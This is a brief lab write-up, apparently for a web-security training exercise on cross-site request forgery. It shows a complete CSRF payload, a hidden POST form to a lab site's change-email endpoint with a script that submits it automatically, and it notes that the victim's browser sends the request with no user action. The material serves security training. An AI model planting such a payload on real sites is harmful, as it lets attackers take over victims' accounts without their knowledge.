## Lab: CSRF vulnerability with no defenses

**payload :**
```
<form action="https://0a610074040e72ed805899bf00bd007d.web-security-academy.net/my-account/change-email" method="POST">

<input type="hidden" name="email" value="s0vndfve@gmail.com">

</form>

<script>
document.forms[0].submit();
</script>

```

this last js part will make the victim browser to execute the above http request without any action from the user like clicking any submit
button or smtg.




